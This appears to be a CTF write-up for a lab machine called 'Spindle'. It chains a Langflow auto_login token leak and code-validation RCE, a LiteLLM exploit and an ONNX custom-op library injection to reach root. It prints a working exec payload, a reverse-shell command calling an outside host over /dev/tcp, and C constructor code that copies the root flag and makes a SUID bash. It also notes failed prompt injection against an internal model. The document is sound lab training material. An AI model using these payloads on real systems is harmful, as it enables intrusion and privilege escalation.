# HTB — Spindle Writeup

## Overview

| Field | Value |
|---|---|
| Target | `spindle.htb` |
| Initial Foothold | Langflow 1.10.0 — Auth bypass + RCE |
| Lateral Pivot | LiteLLM 1.83.3 on Docker host (`172.17.0.1:4000`) |
| Privilege Escalation | ONNX custom op library injection via `spindle-model-server.service` |
| Final Flag | `/root/root.txt` |

---

## 1. Enumeration

### Nmap Scan

```bash
nmap -sC -sV -p- spindle.htb
```

Open ports:

- **22** — SSH
- **80** — HTTP (redirects to `http://spindle.htb/`)

### Hosts File

Added the domain to `/etc/hosts`:

```bash
echo "<TARGET_IP> spindle.htb" >> /etc/hosts
```

### Web Application

Browsing to `http://spindle.htb/` revealed a **Langflow 1.10.0** instance with `auto_login` enabled. Three flows were visible:

- Spindle Knowledge Base
- Spindle Incident Classifier
- Spindle Model Health Check

> [!note]
> Other writeup summaries mention port 21 (FTP) being open. On this instance, initial enumeration showed only 22/80, and the FTP/PCAP path was not required.

---

## 2. Initial Foothold — Langflow RCE

### 2.1 Authentication Bypass (CVE-2026-9103)

Langflow's `auto_login` feature issues a **superuser bearer token** without authentication when `AUTO_LOGIN` is enabled (default in affected versions).

```bash
curl http://spindle.htb/api/v1/auto_login
```

Response:

```json
{
  "access_token": "eyJhbGciOiJIUzI1NiIs...",
  "refresh_token": null,
  "token_type": "bearer"
}
```

This confirms **CVE-2026-9103** — unauthenticated superuser token disclosure.

### 2.2 Code Execution via `/api/v1/validate/code`

The `/api/v1/validate/code` endpoint passes user-supplied Python to `exec()` without sandboxing. Placing the payload in a function's **default argument** causes it to evaluate at definition time.

```bash
curl -X POST http://spindle.htb/api/v1/validate/code \
  -H "Authorization: Bearer <TOKEN>" \
  -H "Content-Type: application/json" \
  -d '{"code":"def exploit(_=(lambda r: (_ for _ in ()).throw(Exception(f\"{r.stdout}{r.stderr}\")))(__import__(\"subprocess\").run(\"id\", shell=True, capture_output=True, text=True))): pass"}'
```

Response:

```json
{"imports":{"errors":[]},"function":{"errors":["uid=1000(user) gid=0(root) groups=0(root)\n"]}}
```

Command execution confirmed as `user` (`gid=0(root)`).

> [!tip]
> This chains **CVE-2026-9103** (token leak) with **CVE-2026-8481 / CVE-2026-9198** (validate/code RCE).

### 2.3 Reverse Shell

Initial reverse shell payloads failed:

- `bash -i >& /dev/tcp/...` → `/bin/sh: Syntax error: Bad fd number` (dash does not support `>&`)
- Wrapping in single quotes inside the PoC → Python syntax error (quote collision)

**Working approach** — Exploit-DB PoC `52675.py` with `bash -c`:

```bash
python3 52675.py -u http://spindle.htb/ -c "bash -c \"bash -i >& /dev/tcp/10.10.16.63/4444 0>&1\""
```

> [!warning] Metasploit Attempt
> `exploit/multi/http/langflow_unauth_rce_cve_2026_9198` failed with:
> - `Cannot reliably check exploitability` (module tested on 1.8.4, target is 1.10.0)
> - `Could not retrieve SUPERUSER API key from /api/v1/auto_login` even with `RPORT 80` and `ForceExploit true`
>
> The module's request construction did not match the target. Manual PoC was used instead.

---

## 3. Container Enumeration

### 3.1 Environment

`linpeas` revealed the process runs inside a **Docker container** (`HOSTNAME=952f7dc9f296`, `HOME=/app/data`, `PWD=/app`).

Interesting environment variables:

```text
LANGFLOW_AUTO_LOGIN=true
LANGFLOW_SKIP_AUTH_AUTO_LOGIN=true
OPENAI_API_BASE=http://172.17.0.1:4000/v1
OPENAI_API_KEY=sk-fba04132a...
```

### 3.2 Container Escape Checks

```bash
grep -E 'Cap(Inh|Prm|Eff|Bnd)|Seccomp|NoNewPrivs' /proc/self/status
```

```text
CapInh: 0000000000000000
CapPrm: 0000000000000000
CapEff: 0000000000000000
CapBnd: 00000000a00425fb
NoNewPrivs: 0
Seccomp: 2
```

- `CapEff` is **all zeros** — no effective capabilities.
- No `docker.sock` found.
- `capsh` not installed (used `/proc/self/status` instead).

> [!failure] Dead End
> Capability-based and Docker-socket container escapes are **not possible**. Focus shifted to the `root` group membership (`gid=0`) and the leaked `OPENAI_API_KEY`.

---

## 4. Lateral Movement — LiteLLM

### 4.1 User Flag
```bash
cat /home/litellm/user.txt
```

```
a5f80461f18...
```

Before looking for a way to get root shell, I first obtain the user flag.  
### 4.2 Service Discovery

```bash
curl http://172.17.0.1:4000/v1/models \
  -H "Authorization: Bearer sk-fba04132a..."
```

```json
{"data":[{"id":"internal-knowledge","object":"model","created":1677610602,"owned_by":"openai"}],"object":"list"}
```

The key is valid — a **virtual key**, not the master key (`/user/list` returned `{"detail":"not found"}`).

### 4.3 Version Fingerprint

```bash
curl -H "Authorization: Bearer sk-..." http://172.17.0.1:4000/health/readiness
```

```json
{"status":"healthy","db":"Not connected","cache":null,"litellm_version":"1.83.3",...}
```

> [!important]
> **LiteLLM 1.83.3** is vulnerable to **CVE-2026-40217** (affected range: 1.81.8 – before 1.83.10).

### 4.4 Model Probing (Dead End)

Queried the `internal-knowledge` model with prompt-injection attempts. Responses were hallucinated filler ("Bank", "Salesforce") with no verifiable details — no actionable intelligence.

### 4.5 Exploitation — CVE-2026-40217

Used the public PoC:

```text
https://github.com/learner202649/CVE-2026-40217-PoC
```

Result: **shell on the LiteLLM host** (`172.17.0.1`).

> [!success]
> Moved from the Langflow container to the Docker host via the leaked virtual key and the LiteLLM sandbox escape.

---

## 5. Privilege Escalation — ONNX Custom Op Injection

### 5.1 Service Discovery

`linpeas` flagged an unusual service: **`spindle-model-server.service`**.

The Python loader (`spindle-model-server.py`) loads an ONNX model and registers custom op libraries from the manifest:

```python
for relative in manifest.get("custom_ops", []):
    library = (PACKAGE / relative).resolve()
    if not inside(library):
        raise SystemExit("custom op path escapes package")
    opts.register_custom_ops_library(str(library))
```

> [!vulnerability]
> The `inside()` check only prevents **path traversal** — it does **not** validate library trustworthiness. `register_custom_ops_library` calls `dlopen`, which executes ELF **constructors** on load.

### 5.2 Preconditions

- Model package: `/var/lib/spindle/models/current`
- `manifest.json` present and **read-write** for the current user
- Service runs as **root**

### 5.3 Malicious Shared Library

```c
#include <stdio.h>
#include <stdlib.h>
#include <sys/types.h>
#include <unistd.h>

__attribute__((constructor))
static void pwn(void) {
    system("cat /root/root.txt > /tmp/root_flag.txt; chmod 666 /tmp/root_flag.txt");
    system("cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash");
}
```

Compile:

```bash
gcc -shared -fPIC -o /var/lib/spindle/models/current/poc.so poc.c
```

> [!note]
> An empty `RegisterCustomOps` was initially included but removed — the constructor runs during `dlopen`, before any symbol lookup, so the symbol is unnecessary.

### 5.4 Manifest Injection

Edit `/var/lib/spindle/models/current/manifest.json`:

```json
"custom_ops": ["poc.so"]
```

### 5.5 Trigger and Root

Wait for the service to execute. On load, the constructor executes as root.

```bash
cat /tmp/root_flag.txt
```

> [!success] Root Flag
> `/root/root.txt` captured.

Fallback SUID shell:

```bash
/tmp/rootbash -p
```

---

## 6. Attack Chain Summary

```text
Nmap (22, 80)
  └─> Langflow 1.10.0 (auto_login)
        ├─ CVE-2026-9103: GET /api/v1/auto_login → SUPERUSER token
        └─ CVE-2026-9198: POST /api/v1/validate/code → RCE (user, gid=0)
              └─ linpeas → OPENAI_API_KEY + 172.17.0.1:4000
                    ├─ CapEff=0, no docker.sock → escape blocked
                    └─ LiteLLM 1.83.3 (virtual key valid)
                          └─ CVE-2026-40217 PoC → host shell
                                └─ spindle-model-server.service (root)
                                      └─ ONNX custom_ops injection (poc.so)
                                            └─ constructor → root flag
```

---

## 7. Key Takeaways

- **Read environment variables early** — the `OPENAI_API_KEY` was the pivot to the entire second stage.
- **Version fingerprinting pays off** — `/health/readiness` gave the exact LiteLLM version, enabling precise CVE selection.
- **Tool compatibility is not target failure** — Metasploit's check failed on a version it wasn't written for; the manual PoC worked.
- **Path containment ≠ trust validation** — the ONNX loader checked for traversal but not for malicious native code.
- **ELF constructors run on `dlopen`** — no exported symbol is required for code execution during library registration.

---

## 8. Dead Ends (Documented for Completeness)

- FTP/PCAP IDOR path (not required on this instance)
- Metasploit Langflow module (version mismatch)
- LiteLLM management API (`/user/list` → 404, `db: Not connected`)
- LiteLLM `/ui` (not enabled)
- `internal-knowledge` model prompt injection (hallucinated output)
- Capability-based container escape (`CapEff=0`, no `docker.sock`)